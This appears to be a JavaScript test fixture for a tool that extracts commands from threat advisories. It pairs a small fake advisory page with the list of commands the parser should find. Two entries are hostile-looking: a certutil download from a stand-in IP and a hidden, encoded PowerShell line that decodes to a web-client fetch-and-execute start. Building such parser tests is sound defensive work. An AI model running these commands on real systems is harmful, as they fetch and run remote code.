// Test fixtures only: a tiny made-up advisory page. Not real report content, not a real advisory.
export const FIXTURE_URL = "https://example.invalid/fixture-advisory";

export const FIXTURE_HTML = `<html><head><title>x</title><script>var c = "certutil.exe -x";</script></head><body><nav>menu</nav><main>
<h2>Technical Details</h2>
<p>The actor ran <code>certutil.exe -urlcache -split -f http://203.0.113.9/a.txt a.txt</code> and later
<code>powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA</code>.
Technique T1105 is described here, and T1059.001 too.</p>
<h2>Other</h2>
<p>Single words such as <code>certutil</code> are not commands. Neither is <code>Get-Thing -x</code>.</p>
<pre>reg.exe query HKLM\\Software\\Vendor3
cmd.exe /c dir C:\\Temp\\folder1</pre>
<p>ipconfig.exe /all</p>
<p>Prose that starts with certutil is a sentence, not a command.</p>
<h2>Appendix: MITRE ATT&amp;CK Techniques</h2>
<table><tr><td>T1218</td><td>Signed Binary Proxy Execution</td><td>The actor used certutil to fetch files.</td></tr></table>
</main></body></html>`;

/** Exact commands the fixture contains, in order of appearance. */
export const FIXTURE_COMMANDS = [
  "certutil.exe -urlcache -split -f http://203.0.113.9/a.txt a.txt",
  "powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA",
  "reg.exe query HKLM\\Software\\Vendor3",
  "cmd.exe /c dir C:\\Temp\\folder1",
  "ipconfig.exe /all",
];

export const FIXTURE_EXES = new Set(["certutil.exe", "powershell.exe", "reg.exe", "cmd.exe", "ipconfig.exe"]);
